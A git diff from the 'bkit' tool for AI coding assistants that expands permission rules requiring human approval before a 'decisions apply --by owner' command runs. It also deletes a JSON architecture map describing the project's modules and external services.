+Bash(./*/bkit decisions apply --by owner)
+Bash(./*/bkit decisions apply --by owner *)
+Bash(./*/bkit decisions apply * --by owner)
+Bash(./*/bkit decisions apply * --by owner *)
+Bash(/*/bkit decisions apply --by=owner)
+Bash(/*/bkit decisions apply --by=owner *)
+Bash(/*/bkit decisions apply * --by=owner)
+Bash(/*/bkit decisions apply * --by=owner *)
+Bash(/*/bkit decisions apply --by owner)
+Bash(/*/bkit decisions apply --by owner *)
+Bash(/*/bkit decisions apply * --by owner)
+Bash(/*/bkit decisions apply * --by owner *)
+Bash("/*/bkit" decisions apply --by=owner)
+Bash("/*/bkit" decisions apply --by=owner *)
+Bash("/*/bkit" decisions apply * --by=owner)
+Bash("/*/bkit" decisions apply * --by=owner *)
+Bash("/*/bkit" decisions apply --by owner)
+Bash("/*/bkit" decisions apply --by owner *)
+Bash("/*/bkit" decisions apply * --by owner)
+Bash("/*/bkit" decisions apply * --by owner *)
+Bash(pnpm bkit decisions apply --by=owner)
+Bash(pnpm bkit decisions apply --by=owner *)
+Bash(pnpm bkit decisions apply * --by=owner)
+Bash(pnpm bkit decisions apply * --by=owner *)
+Bash(pnpm bkit decisions apply --by owner)
+Bash(pnpm bkit decisions apply --by owner *)
+Bash(pnpm bkit decisions apply * --by owner)
+Bash(pnpm bkit decisions apply * --by owner *)
+Bash(pnpm exec bkit decisions apply --by=owner)
+Bash(pnpm exec bkit decisions apply --by=owner *)
+Bash(pnpm exec bkit decisions apply * --by=owner)
+Bash(pnpm exec bkit decisions apply * --by=owner *)
+Bash(pnpm exec bkit decisions apply --by owner)
+Bash(pnpm exec bkit decisions apply --by owner *)
+Bash(pnpm exec bkit decisions apply * --by owner)
+Bash(pnpm exec bkit decisions apply * --by owner *)
+Bash(npx bkit decisions apply --by=owner)
+Bash(npx bkit decisions apply --by=owner *)
+Bash(npx bkit decisions apply * --by=owner)
+Bash(npx bkit decisions apply * --by=owner *)
+Bash(npx bkit decisions apply --by owner)
+Bash(npx bkit decisions apply --by owner *)
+Bash(npx bkit decisions apply * --by owner)
+Bash(npx bkit decisions apply * --by owner *)
+Bash(node */cli.js decisions apply --by=owner)
+Bash(node */cli.js decisions apply --by=owner *)
+Bash(node */cli.js decisions apply * --by=owner)
+Bash(node */cli.js decisions apply * --by=owner *)
+Bash(node */cli.js decisions apply --by owner)
+Bash(node */cli.js decisions apply --by owner *)
+Bash(node */cli.js decisions apply * --by owner)
+Bash(node */cli.js decisions apply * --by owner *)
+Bash(tsx */cli.js decisions apply --by=owner)
+Bash(tsx */cli.js decisions apply --by=owner *)
+Bash(tsx */cli.js decisions apply * --by=owner)
+Bash(tsx */cli.js decisions apply * --by=owner *)
+Bash(tsx */cli.js decisions apply --by owner)
+Bash(tsx */cli.js decisions apply --by owner *)
+Bash(tsx */cli.js decisions apply * --by owner)
+Bash(tsx */cli.js decisions apply * --by owner *)
+Bash(pnpm tsx */cli.js decisions apply --by=owner)
+Bash(pnpm tsx */cli.js decisions apply --by=owner *)
+Bash(pnpm tsx */cli.js decisions apply * --by=owner)
+Bash(pnpm tsx */cli.js decisions apply * --by=owner *)
+Bash(pnpm tsx */cli.js decisions apply --by owner)
+Bash(pnpm tsx */cli.js decisions apply --by owner *)
+Bash(pnpm tsx */cli.js decisions apply * --by owner)
+Bash(pnpm tsx */cli.js decisions apply * --by owner *)
+Bash(pnpm exec tsx */cli.js decisions apply --by=owner)
+Bash(pnpm exec tsx */cli.js decisions apply --by=owner *)
+Bash(pnpm exec tsx */cli.js decisions apply * --by=owner)
+Bash(pnpm exec tsx */cli.js decisions apply * --by=owner *)
+Bash(pnpm exec tsx */cli.js decisions apply --by owner)
+Bash(pnpm exec tsx */cli.js decisions apply --by owner *)
+Bash(pnpm exec tsx */cli.js decisions apply * --by owner)
+Bash(pnpm exec tsx */cli.js decisions apply * --by owner *)
+Bash(node */cli.ts decisions apply --by=owner)
+Bash(node */cli.ts decisions apply --by=owner *)
+Bash(node */cli.ts decisions apply * --by=owner)
+Bash(node */cli.ts decisions apply * --by=owner *)
+Bash(node */cli.ts decisions apply --by owner)
+Bash(node */cli.ts decisions apply --by owner *)
+Bash(node */cli.ts decisions apply * --by owner)
+Bash(node */cli.ts decisions apply * --by owner *)
+Bash(tsx */cli.ts decisions apply --by=owner)
+Bash(tsx */cli.ts decisions apply --by=owner *)
+Bash(tsx */cli.ts decisions apply * --by=owner)
+Bash(tsx */cli.ts decisions apply * --by=owner *)
+Bash(tsx */cli.ts decisions apply --by owner)
+Bash(tsx */cli.ts decisions apply --by owner *)
+Bash(tsx */cli.ts decisions apply * --by owner)
+Bash(tsx */cli.ts decisions apply * --by owner *)
+Bash(pnpm tsx */cli.ts decisions apply --by=owner)
+Bash(pnpm tsx */cli.ts decisions apply --by=owner *)
+Bash(pnpm tsx */cli.ts decisions apply * --by=owner)
+Bash(pnpm tsx */cli.ts decisions apply * --by=owner *)
+Bash(pnpm tsx */cli.ts decisions apply --by owner)
+Bash(pnpm tsx */cli.ts decisions apply --by owner *)
+Bash(pnpm tsx */cli.ts decisions apply * --by owner)
+Bash(pnpm tsx */cli.ts decisions apply * --by owner *)
+Bash(pnpm exec tsx */cli.ts decisions apply --by=owner)
+Bash(pnpm exec tsx */cli.ts decisions apply --by=owner *)
+Bash(pnpm exec tsx */cli.ts decisions apply * --by=owner)
+Bash(pnpm exec tsx */cli.ts decisions apply * --by=owner *)
+Bash(pnpm exec tsx */cli.ts decisions apply --by owner)
+Bash(pnpm exec tsx */cli.ts decisions apply --by owner *)
+Bash(pnpm exec tsx */cli.ts decisions apply * --by owner)
+Bash(pnpm exec tsx */cli.ts decisions apply * --by owner *)
+Bash(cd * && bkit decisions apply --by=owner)
+Bash(cd * && bkit decisions apply --by=owner *)
+Bash(cd * && bkit decisions apply * --by=owner)
+Bash(cd * && bkit decisions apply * --by=owner *)
+Bash(cd * && bkit decisions apply --by owner)
+Bash(cd * && bkit decisions apply --by owner *)
+Bash(cd * && bkit decisions apply * --by owner)
+Bash(cd * && bkit decisions apply * --by owner *)
+Bash(cd * && ./*/bkit decisions apply --by=owner)
+Bash(cd * && ./*/bkit decisions apply --by=owner *)
+Bash(cd * && ./*/bkit decisions apply * --by=owner)
+Bash(cd * && ./*/bkit decisions apply * --by=owner *)
+Bash(cd * && ./*/bkit decisions apply --by owner)
+Bash(cd * && ./*/bkit decisions apply --by owner *)
+Bash(cd * && ./*/bkit decisions apply * --by owner)
+Bash(cd * && ./*/bkit decisions apply * --by owner *)
+Bash(cd * && /*/bkit decisions apply --by=owner)
+Bash(cd * && /*/bkit decisions apply --by=owner *)
+Bash(cd * && /*/bkit decisions apply * --by=owner)
+Bash(cd * && /*/bkit decisions apply * --by=owner *)
+Bash(cd * && /*/bkit decisions apply --by owner)
+Bash(cd * && /*/bkit decisions apply --by owner *)
+Bash(cd * && /*/bkit decisions apply * --by owner)
+Bash(cd * && /*/bkit decisions apply * --by owner *)
+Bash(cd * && "/*/bkit" decisions apply --by=owner)
+Bash(cd * && "/*/bkit" decisions apply --by=owner *)
+Bash(cd * && "/*/bkit" decisions apply * --by=owner)
+Bash(cd * && "/*/bkit" decisions apply * --by=owner *)
+Bash(cd * && "/*/bkit" decisions apply --by owner)
+Bash(cd * && "/*/bkit" decisions apply --by owner *)
+Bash(cd * && "/*/bkit" decisions apply * --by owner)
+Bash(cd * && "/*/bkit" decisions apply * --by owner *)
+Bash(cd * && pnpm bkit decisions apply --by=owner)
+Bash(cd * && pnpm bkit decisions apply --by=owner *)
+Bash(cd * && pnpm bkit decisions apply * --by=owner)
+Bash(cd * && pnpm bkit decisions apply * --by=owner *)
+Bash(cd * && pnpm bkit decisions apply --by owner)
+Bash(cd * && pnpm bkit decisions apply --by owner *)
+Bash(cd * && pnpm bkit decisions apply * --by owner)
+Bash(cd * && pnpm bkit decisions apply * --by owner *)
+Bash(cd * && pnpm exec bkit decisions apply --by=owner)
+Bash(cd * && pnpm exec bkit decisions apply --by=owner *)
+Bash(cd * && pnpm exec bkit decisions apply * --by=owner)
+Bash(cd * && pnpm exec bkit decisions apply * --by=owner *)
+Bash(cd * && pnpm exec bkit decisions apply --by owner)
+Bash(cd * && pnpm exec bkit decisions apply --by owner *)
+Bash(cd * && pnpm exec bkit decisions apply * --by owner)
+Bash(cd * && pnpm exec bkit decisions apply * --by owner *)
+Bash(cd * && npx bkit decisions apply --by=owner)
+Bash(cd * && npx bkit decisions apply --by=owner *)
+Bash(cd * && npx bkit decisions apply * --by=owner)
+Bash(cd * && npx bkit decisions apply * --by=owner *)
+Bash(cd * && npx bkit decisions apply --by owner)
+Bash(cd * && npx bkit decisions apply --by owner *)
+Bash(cd * && npx bkit decisions apply * --by owner)
+Bash(cd * && npx bkit decisions apply * --by owner *)
+Bash(cd * && node */cli.js decisions apply --by=owner)
+Bash(cd * && node */cli.js decisions apply --by=owner *)
+Bash(cd * && node */cli.js decisions apply * --by=owner)
+Bash(cd * && node */cli.js decisions apply * --by=owner *)
+Bash(cd * && node */cli.js decisions apply --by owner)
+Bash(cd * && node */cli.js decisions apply --by owner *)
+Bash(cd * && node */cli.js decisions apply * --by owner)
+Bash(cd * && node */cli.js decisions apply * --by owner *)
+Bash(cd * && tsx */cli.js decisions apply --by=owner)
+Bash(cd * && tsx */cli.js decisions apply --by=owner *)
+Bash(cd * && tsx */cli.js decisions apply * --by=owner)
+Bash(cd * && tsx */cli.js decisions apply * --by=owner *)
+Bash(cd * && tsx */cli.js decisions apply --by owner)
+Bash(cd * && tsx */cli.js decisions apply --by owner *)
+Bash(cd * && tsx */cli.js decisions apply * --by owner)
+Bash(cd * && tsx */cli.js decisions apply * --by owner *)
+Bash(cd * && pnpm tsx */cli.js decisions apply --by=owner)
+Bash(cd * && pnpm tsx */cli.js decisions apply --by=owner *)
+Bash(cd * && pnpm tsx */cli.js decisions apply * --by=owner)
+Bash(cd * && pnpm tsx */cli.js decisions apply * --by=owner *)
+Bash(cd * && pnpm tsx */cli.js decisions apply --by owner)
+Bash(cd * && pnpm tsx */cli.js decisions apply --by owner *)
+Bash(cd * && pnpm tsx */cli.js decisions apply * --by owner)
+Bash(cd * && pnpm tsx */cli.js decisions apply * --by owner *)
+Bash(cd * && pnpm exec tsx */cli.js decisions apply --by=owner)
+Bash(cd * && pnpm exec tsx */cli.js decisions apply --by=owner *)
+Bash(cd * && pnpm exec tsx */cli.js decisions apply * --by=owner)
+Bash(cd * && pnpm exec tsx */cli.js decisions apply * --by=owner *)
+Bash(cd * && pnpm exec tsx */cli.js decisions apply --by owner)
+Bash(cd * && pnpm exec tsx */cli.js decisions apply --by owner *)
+Bash(cd * && pnpm exec tsx */cli.js decisions apply * --by owner)
+Bash(cd * && pnpm exec tsx */cli.js decisions apply * --by owner *)
+Bash(cd * && node */cli.ts decisions apply --by=owner)
+Bash(cd * && node */cli.ts decisions apply --by=owner *)
+Bash(cd * && node */cli.ts decisions apply * --by=owner)
+Bash(cd * && node */cli.ts decisions apply * --by=owner *)
+Bash(cd * && node */cli.ts decisions apply --by owner)
+Bash(cd * && node */cli.ts decisions apply --by owner *)
+Bash(cd * && node */cli.ts decisions apply * --by owner)
+Bash(cd * && node */cli.ts decisions apply * --by owner *)
+Bash(cd * && tsx */cli.ts decisions apply --by=owner)
+Bash(cd * && tsx */cli.ts decisions apply --by=owner *)
+Bash(cd * && tsx */cli.ts decisions apply * --by=owner)
+Bash(cd * && tsx */cli.ts decisions apply * --by=owner *)
+Bash(cd * && tsx */cli.ts decisions apply --by owner)
+Bash(cd * && tsx */cli.ts decisions apply --by owner *)
+Bash(cd * && tsx */cli.ts decisions apply * --by owner)
+Bash(cd * && tsx */cli.ts decisions apply * --by owner *)
+Bash(cd * && pnpm tsx */cli.ts decisions apply --by=owner)
+Bash(cd * && pnpm tsx */cli.ts decisions apply --by=owner *)
+Bash(cd * && pnpm tsx */cli.ts decisions apply * --by=owner)
+Bash(cd * && pnpm tsx */cli.ts decisions apply * --by=owner *)
+Bash(cd * && pnpm tsx */cli.ts decisions apply --by owner)
+Bash(cd * && pnpm tsx */cli.ts decisions apply --by owner *)
+Bash(cd * && pnpm tsx */cli.ts decisions apply * --by owner)
+Bash(cd * && pnpm tsx */cli.ts decisions apply * --by owner *)
+Bash(cd * && pnpm exec tsx */cli.ts decisions apply --by=owner)
+Bash(cd * && pnpm exec tsx */cli.ts decisions apply --by=owner *)
+Bash(cd * && pnpm exec tsx */cli.ts decisions apply * --by=owner)
+Bash(cd * && pnpm exec tsx */cli.ts decisions apply * --by=owner *)
+Bash(cd * && pnpm exec tsx */cli.ts decisions apply --by owner)
+Bash(cd * && pnpm exec tsx */cli.ts decisions apply --by owner *)
+Bash(cd * && pnpm exec tsx */cli.ts decisions apply * --by owner)
+Bash(cd * && pnpm exec tsx */cli.ts decisions apply * --by owner *)
 ```
 
 ### allow-env-example
@@ -10419,14 +10674,246 @@ WebSearch
   "webfetch": "allow",
   "bash": {
     "*": "allow",
-    "*decisions apply --by=owner": "ask",
-    "*decisions apply --by=owner *": "ask",
-    "*decisions apply * --by=owner": "ask",
-    "*decisions apply * --by=owner *": "ask",
-    "*decisions apply --by owner": "ask",
-    "*decisions apply --by owner *": "ask",
-    "*decisions apply * --by owner": "ask",
-    "*decisions apply * --by owner *": "ask",
+    "bkit decisions apply --by=owner": "ask",
+    "bkit decisions apply --by=owner *": "ask",
+    "bkit decisions apply * --by=owner": "ask",
+    "bkit decisions apply * --by=owner *": "ask",
+    "bkit decisions apply --by owner": "ask",
+    "bkit decisions apply --by owner *": "ask",
+    "bkit decisions apply * --by owner": "ask",
+    "bkit decisions apply * --by owner *": "ask",
+    "./*/bkit decisions apply --by=owner": "ask",
+    "./*/bkit decisions apply --by=owner *": "ask",
+    "./*/bkit decisions apply * --by=owner": "ask",
+    "./*/bkit decisions apply * --by=owner *": "ask",
+    "./*/bkit decisions apply --by owner": "ask",
+    "./*/bkit decisions apply --by owner *": "ask",
+    "./*/bkit decisions apply * --by owner": "ask",
+    "./*/bkit decisions apply * --by owner *": "ask",
+    "/*/bkit decisions apply --by=owner": "ask",
+    "/*/bkit decisions apply --by=owner *": "ask",
+    "/*/bkit decisions apply * --by=owner": "ask",
+    "/*/bkit decisions apply * --by=owner *": "ask",
+    "/*/bkit decisions apply --by owner": "ask",
+    "/*/bkit decisions apply --by owner *": "ask",
+    "/*/bkit decisions apply * --by owner": "ask",
+    "/*/bkit decisions apply * --by owner *": "ask",
+    "\"/*/bkit\" decisions apply --by=owner": "ask",
+    "\"/*/bkit\" decisions apply --by=owner *": "ask",
+    "\"/*/bkit\" decisions apply * --by=owner": "ask",
+    "\"/*/bkit\" decisions apply * --by=owner *": "ask",
+    "\"/*/bkit\" decisions apply --by owner": "ask",
+    "\"/*/bkit\" decisions apply --by owner *": "ask",
+    "\"/*/bkit\" decisions apply * --by owner": "ask",
+    "\"/*/bkit\" decisions apply * --by owner *": "ask",
+    "pnpm bkit decisions apply --by=owner": "ask",
+    "pnpm bkit decisions apply --by=owner *": "ask",
+    "pnpm bkit decisions apply * --by=owner": "ask",
+    "pnpm bkit decisions apply * --by=owner *": "ask",
+    "pnpm bkit decisions apply --by owner": "ask",
+    "pnpm bkit decisions apply --by owner *": "ask",
+    "pnpm bkit decisions apply * --by owner": "ask",
+    "pnpm bkit decisions apply * --by owner *": "ask",
+    "pnpm exec bkit decisions apply --by=owner": "ask",
+    "pnpm exec bkit decisions apply --by=owner *": "ask",
+    "pnpm exec bkit decisions apply * --by=owner": "ask",
+    "pnpm exec bkit decisions apply * --by=owner *": "ask",
+    "pnpm exec bkit decisions apply --by owner": "ask",
+    "pnpm exec bkit decisions apply --by owner *": "ask",
+    "pnpm exec bkit decisions apply * --by owner": "ask",
+    "pnpm exec bkit decisions apply * --by owner *": "ask",
+    "npx bkit decisions apply --by=owner": "ask",
+    "npx bkit decisions apply --by=owner *": "ask",
+    "npx bkit decisions apply * --by=owner": "ask",
+    "npx bkit decisions apply * --by=owner *": "ask",
+    "npx bkit decisions apply --by owner": "ask",
+    "npx bkit decisions apply --by owner *": "ask",
+    "npx bkit decisions apply * --by owner": "ask",
+    "npx bkit decisions apply * --by owner *": "ask",
+    "node */cli.js decisions apply --by=owner": "ask",
+    "node */cli.js decisions apply --by=owner *": "ask",
+    "node */cli.js decisions apply * --by=owner": "ask",
+    "node */cli.js decisions apply * --by=owner *": "ask",
+    "node */cli.js decisions apply --by owner": "ask",
+    "node */cli.js decisions apply --by owner *": "ask",
+    "node */cli.js decisions apply * --by owner": "ask",
+    "node */cli.js decisions apply * --by owner *": "ask",
+    "tsx */cli.js decisions apply --by=owner": "ask",
+    "tsx */cli.js decisions apply --by=owner *": "ask",
+    "tsx */cli.js decisions apply * --by=owner": "ask",
+    "tsx */cli.js decisions apply * --by=owner *": "ask",
+    "tsx */cli.js decisions apply --by owner": "ask",
+    "tsx */cli.js decisions apply --by owner *": "ask",
+    "tsx */cli.js decisions apply * --by owner": "ask",
+    "tsx */cli.js decisions apply * --by owner *": "ask",
+    "pnpm tsx */cli.js decisions apply --by=owner": "ask",
+    "pnpm tsx */cli.js decisions apply --by=owner *": "ask",
+    "pnpm tsx */cli.js decisions apply * --by=owner": "ask",
+    "pnpm tsx */cli.js decisions apply * --by=owner *": "ask",
+    "pnpm tsx */cli.js decisions apply --by owner": "ask",
+    "pnpm tsx */cli.js decisions apply --by owner *": "ask",
+    "pnpm tsx */cli.js decisions apply * --by owner": "ask",
+    "pnpm tsx */cli.js decisions apply * --by owner *": "ask",
+    "pnpm exec tsx */cli.js decisions apply --by=owner": "ask",
+    "pnpm exec tsx */cli.js decisions apply --by=owner *": "ask",
+    "pnpm exec tsx */cli.js decisions apply * --by=owner": "ask",
+    "pnpm exec tsx */cli.js decisions apply * --by=owner *": "ask",
+    "pnpm exec tsx */cli.js decisions apply --by owner": "ask",
+    "pnpm exec tsx */cli.js decisions apply --by owner *": "ask",
+    "pnpm exec tsx */cli.js decisions apply * --by owner": "ask",
+    "pnpm exec tsx */cli.js decisions apply * --by owner *": "ask",
+    "node */cli.ts decisions apply --by=owner": "ask",
+    "node */cli.ts decisions apply --by=owner *": "ask",
+    "node */cli.ts decisions apply * --by=owner": "ask",
+    "node */cli.ts decisions apply * --by=owner *": "ask",
+    "node */cli.ts decisions apply --by owner": "ask",
+    "node */cli.ts decisions apply --by owner *": "ask",
+    "node */cli.ts decisions apply * --by owner": "ask",
+    "node */cli.ts decisions apply * --by owner *": "ask",
+    "tsx */cli.ts decisions apply --by=owner": "ask",
+    "tsx */cli.ts decisions apply --by=owner *": "ask",
+    "tsx */cli.ts decisions apply * --by=owner": "ask",
+    "tsx */cli.ts decisions apply * --by=owner *": "ask",
+    "tsx */cli.ts decisions apply --by owner": "ask",
+    "tsx */cli.ts decisions apply --by owner *": "ask",
+    "tsx */cli.ts decisions apply * --by owner": "ask",
+    "tsx */cli.ts decisions apply * --by owner *": "ask",
+    "pnpm tsx */cli.ts decisions apply --by=owner": "ask",
+    "pnpm tsx */cli.ts decisions apply --by=owner *": "ask",
+    "pnpm tsx */cli.ts decisions apply * --by=owner": "ask",
+    "pnpm tsx */cli.ts decisions apply * --by=owner *": "ask",
+    "pnpm tsx */cli.ts decisions apply --by owner": "ask",
+    "pnpm tsx */cli.ts decisions apply --by owner *": "ask",
+    "pnpm tsx */cli.ts decisions apply * --by owner": "ask",
+    "pnpm tsx */cli.ts decisions apply * --by owner *": "ask",
+    "pnpm exec tsx */cli.ts decisions apply --by=owner": "ask",
+    "pnpm exec tsx */cli.ts decisions apply --by=owner *": "ask",
+    "pnpm exec tsx */cli.ts decisions apply * --by=owner": "ask",
+    "pnpm exec tsx */cli.ts decisions apply * --by=owner *": "ask",
+    "pnpm exec tsx */cli.ts decisions apply --by owner": "ask",
+    "pnpm exec tsx */cli.ts decisions apply --by owner *": "ask",
+    "pnpm exec tsx */cli.ts decisions apply * --by owner": "ask",
+    "pnpm exec tsx */cli.ts decisions apply * --by owner *": "ask",
+    "cd * && bkit decisions apply --by=owner": "ask",
+    "cd * && bkit decisions apply --by=owner *": "ask",
+    "cd * && bkit decisions apply * --by=owner": "ask",
+    "cd * && bkit decisions apply * --by=owner *": "ask",
+    "cd * && bkit decisions apply --by owner": "ask",
+    "cd * && bkit decisions apply --by owner *": "ask",
+    "cd * && bkit decisions apply * --by owner": "ask",
+    "cd * && bkit decisions apply * --by owner *": "ask",
+    "cd * && ./*/bkit decisions apply --by=owner": "ask",
+    "cd * && ./*/bkit decisions apply --by=owner *": "ask",
+    "cd * && ./*/bkit decisions apply * --by=owner": "ask",
+    "cd * && ./*/bkit decisions apply * --by=owner *": "ask",
+    "cd * && ./*/bkit decisions apply --by owner": "ask",
+    "cd * && ./*/bkit decisions apply --by owner *": "ask",
+    "cd * && ./*/bkit decisions apply * --by owner": "ask",
+    "cd * && ./*/bkit decisions apply * --by owner *": "ask",
+    "cd * && /*/bkit decisions apply --by=owner": "ask",
+    "cd * && /*/bkit decisions apply --by=owner *": "ask",
+    "cd * && /*/bkit decisions apply * --by=owner": "ask",
+    "cd * && /*/bkit decisions apply * --by=owner *": "ask",
+    "cd * && /*/bkit decisions apply --by owner": "ask",
+    "cd * && /*/bkit decisions apply --by owner *": "ask",
+    "cd * && /*/bkit decisions apply * --by owner": "ask",
+    "cd * && /*/bkit decisions apply * --by owner *": "ask",
+    "cd * && \"/*/bkit\" decisions apply --by=owner": "ask",
+    "cd * && \"/*/bkit\" decisions apply --by=owner *": "ask",
+    "cd * && \"/*/bkit\" decisions apply * --by=owner": "ask",
+    "cd * && \"/*/bkit\" decisions apply * --by=owner *": "ask",
+    "cd * && \"/*/bkit\" decisions apply --by owner": "ask",
+    "cd * && \"/*/bkit\" decisions apply --by owner *": "ask",
+    "cd * && \"/*/bkit\" decisions apply * --by owner": "ask",
+    "cd * && \"/*/bkit\" decisions apply * --by owner *": "ask",
+    "cd * && pnpm bkit decisions apply --by=owner": "ask",
+    "cd * && pnpm bkit decisions apply --by=owner *": "ask",
+    "cd * && pnpm bkit decisions apply * --by=owner": "ask",
+    "cd * && pnpm bkit decisions apply * --by=owner *": "ask",
+    "cd * && pnpm bkit decisions apply --by owner": "ask",
+    "cd * && pnpm bkit decisions apply --by owner *": "ask",
+    "cd * && pnpm bkit decisions apply * --by owner": "ask",
+    "cd * && pnpm bkit decisions apply * --by owner *": "ask",
+    "cd * && pnpm exec bkit decisions apply --by=owner": "ask",
+    "cd * && pnpm exec bkit decisions apply --by=owner *": "ask",
+    "cd * && pnpm exec bkit decisions apply * --by=owner": "ask",
+    "cd * && pnpm exec bkit decisions apply * --by=owner *": "ask",
+    "cd * && pnpm exec bkit decisions apply --by owner": "ask",
+    "cd * && pnpm exec bkit decisions apply --by owner *": "ask",
+    "cd * && pnpm exec bkit decisions apply * --by owner": "ask",
+    "cd * && pnpm exec bkit decisions apply * --by owner *": "ask",
+    "cd * && npx bkit decisions apply --by=owner": "ask",
+    "cd * && npx bkit decisions apply --by=owner *": "ask",
+    "cd * && npx bkit decisions apply * --by=owner": "ask",
+    "cd * && npx bkit decisions apply * --by=owner *": "ask",
+    "cd * && npx bkit decisions apply --by owner": "ask",
+    "cd * && npx bkit decisions apply --by owner *": "ask",
+    "cd * && npx bkit decisions apply * --by owner": "ask",
+    "cd * && npx bkit decisions apply * --by owner *": "ask",
+    "cd * && node */cli.js decisions apply --by=owner": "ask",
# 66 more lines of .bkit/instructions.md not shown

### floorplan/architecture.json
diff --git a/floorplan/architecture.json b/floorplan/architecture.json
deleted file mode 100644
index b553fc1ce..000000000
--- a/floorplan/architecture.json
+++ /dev/null
@@ -1,294 +0,0 @@
-{
-  "$schema": "floorplan/architecture@1",
-  "project": {
-    "name": "bkit",
-    "summary": "Installs a shared engineering process into coding assistants and runs the commands that support designing, building, checking and shipping changes. This is a command-line tool and instruction package, with no application server or database.",
-    "entrypoints": [".bkit/core/engine/cli.ts"]
-  },
-  "ignore": [
-    "dist/**",
-    ".agents/**",
-    ".claude/**",
-    ".cursor/**",
-    ".codex/**",
-    ".opencode/**",
-    "docs/plans/**",
-    "**/fixtures/**",
-    "floorplan/**"
-  ],
-  "nodes": [
-    {
-      "id": "engine",
-      "label": "Command-line engine",
-      "kind": "library",
-      "summary": "Runs installation, workflow commands and shared record handling.",
-      "paths": [".bkit/core/engine/**"],
-      "exclude": ["**/*.test.*", ".bkit/core/engine/audits/**"]
-    },
-    {
-      "id": "engine.commands",
-      "parent": "engine",
-      "label": "Workflow commands",
-      "kind": "feature",
-      "summary": "Coordinates branches, reviews, test runs, progress and shipping.",
-      "paths": [".bkit/core/engine/commands/**"]
-    },
-    {
-      "id": "engine.install",
-      "parent": "engine",
-      "label": "Install and upgrade",
-      "kind": "feature",
-      "summary": "Writes the selected assistant setup while preserving project-owned settings.",
-      "paths": [".bkit/core/engine/install/**", ".bkit/core/engine/commands/install/**"]
-    },
-    {
-      "id": "engine.render",
-      "parent": "engine",
-      "label": "Assistant adapters",
-      "kind": "library",
-      "summary": "Converts shared instructions and model choices into each assistant's format.",
-      "paths": [".bkit/core/engine/render/**"]
-    },
-    {
-      "id": "engine.checks",
-      "parent": "engine",
-      "label": "Setup checks",
-      "kind": "feature",
-      "summary": "Detects missing prerequisites and checks the resulting installation.",
-      "paths": [".bkit/core/engine/checks/**"]
-    },
-    {
-      "id": "engine.records",
-      "parent": "engine",
-      "label": "Progress records",
-      "kind": "data",
-      "summary": "Reads, validates and combines workflow progress, findings and measurements.",
-      "paths": [".bkit/core/engine/ledgers/**"]
-    },
-    {
-      "id": "engine.shared",
-      "parent": "engine",
-      "label": "Shared foundations",
-      "kind": "library",
-      "summary": "Keeps package settings, paths, process calls and common formats consistent.",
-      "paths": [".bkit/core/engine/shared/**"]
-    },
-    {
-      "id": "payload",
-      "label": "Assistant safety hooks",
-      "kind": "library",
-      "summary": "Supplies the reusable checks that assistants run around edits and shell commands.",
-      "paths": [
-        ".bkit/core/hooks/**",
-        ".bkit/core/.claude/**",
-        ".bkit/core/.cursor/**",
-        ".bkit/core/.codex/**",
-        ".bkit/core/.agents/**",
-        ".bkit/core/.opencode/**"
-      ]
-    },
-    {
-      "id": "templates",
-      "label": "Project starter tools",
-      "kind": "script",
-      "summary": "Provides copy-and-own scripts for testing, cloud setup, secrets and repository maintenance.",
-      "paths": [".bkit/templates/**"],
-      "exclude": ["**/*.test.*"]
-    },
-    {
-      "id": "ops",
-      "label": "Repository maintenance",
-      "kind": "script",
-      "summary": "Maintains this repository's checks, capability diagrams and development measurements.",
-      "paths": ["scripts/**"],
-      "exclude": ["**/*.test.*"]
-    },
-    {
-      "id": "ops.graph",
-      "parent": "ops",
-      "label": "Capability ownership",
-      "kind": "script",
-      "summary": "Builds diagrams and checks for competing implementations or callers bypassing their owner.",
-      "paths": ["scripts/graphify/**"]
-    },
-    {
-      "id": "ops.harvest",
-      "parent": "ops",
-      "label": "Workflow measurements",
-      "kind": "script",
-      "summary": "Collects local workflow evidence and produces cross-project measurements.",
-      "paths": ["scripts/harvest/**"]
-    },
-    {
-      "id": "ops.ci",
-      "parent": "ops",
-      "label": "Test and quality runners",
-      "kind": "script",
-      "summary": "Runs the repository checks and reports their outcomes.",
-      "paths": ["scripts/ci/**", "scripts/gate/**", "scripts/slop/**"]
-    },
-    {
-      "id": "tests",
-      "label": "Tests and experiments",
-      "kind": "test",
-      "summary": "Checks engine behavior, shipped instructions, hooks and project templates.",
-      "paths": ["**/*.test.*", "tests/**", "vitest*.ts", ".bkit/core/engine/audits/**"]
-    },
-    {
-      "id": "tests.engine",
-      "parent": "tests",
-      "label": "Engine tests",
-      "kind": "test",
-      "summary": "Checks installation, workflow commands and the common engine contracts.",
-      "paths": [".bkit/core/engine/**/*.test.ts"],
-      "exclude": [".bkit/core/engine/audits/**"]
-    },
-    {
-      "id": "tests.audit",
-      "parent": "tests",
-      "label": "Payload audits",
-      "kind": "test",
-      "summary": "Checks that shipped instructions, hooks and templates preserve their required contracts.",
-      "paths": [".bkit/core/engine/audits/**"]
-    },
-    {
-      "id": "outside",
-      "label": "External tools and services",
-      "kind": "external",
-      "summary": "Connects workflows to repository hosting, issue trackers and model providers."
-    },
-    {
-      "id": "outside.github",
-      "parent": "outside",
-      "label": "GitHub",
-      "kind": "external",
-      "summary": "Hosts source changes, pull requests, issues and automated checks.",
-      "hosts": ["github.com", "api.github.com"]
-    },
-    {
-      "id": "outside.trackers",
-      "parent": "outside",
-      "label": "Optional issue trackers",
-      "kind": "external",
-      "summary": "Stores work items in Linear or Jira when the project selects them.",
-      "hosts": ["api.linear.app", "mcp.linear.app", "mcp.atlassian.com"]
-    }
-  ],
-  "annotations": [
-    {
-      "path": ".bkit/core/engine/commands/workflow/worktrees.ts",
-      "note": "Not a problem — large-file advisory reviewed on 2026-11-05. Creation, resumption, environment preparation and removal form one coherent checkout lifecycle. Keep this file together; reconsider extracting environment preparation if it gains another caller or grows substantially. This is a structural assessment, not a correctness audit.",
-      "tags": ["reviewed"]
-    },
-    {
-      "path": ".bkit/core/engine/commands/workflow/prs.ts",
-      "note": "Not a problem — large-file advisory reviewed on 2026-11-05. Probing, opening, updating, checking and merging pull requests form a coherent interface. Length alone does not justify splitting it. Transport auditing could move later if independently justified. This is a structural assessment, not a correctness audit.",
-      "tags": ["reviewed"]
-    },
-    {
-      "path": ".bkit/core/engine/commands/workflow/fids.ts",
-      "note": "Not a problem — large-file advisory reviewed on 2026-11-05. Parsing, validating, minting and recovering feature identities belong together. Tracker-specific matching is part of that responsibility, and command definitions contribute substantial length. No split is recommended. This is a structural assessment, not a correctness audit.",
-      "tags": ["reviewed"]
-    }
-  ],
-  "edges": [
-    {
-      "from": "engine.install",
-      "to": "payload",
-      "kind": "config",
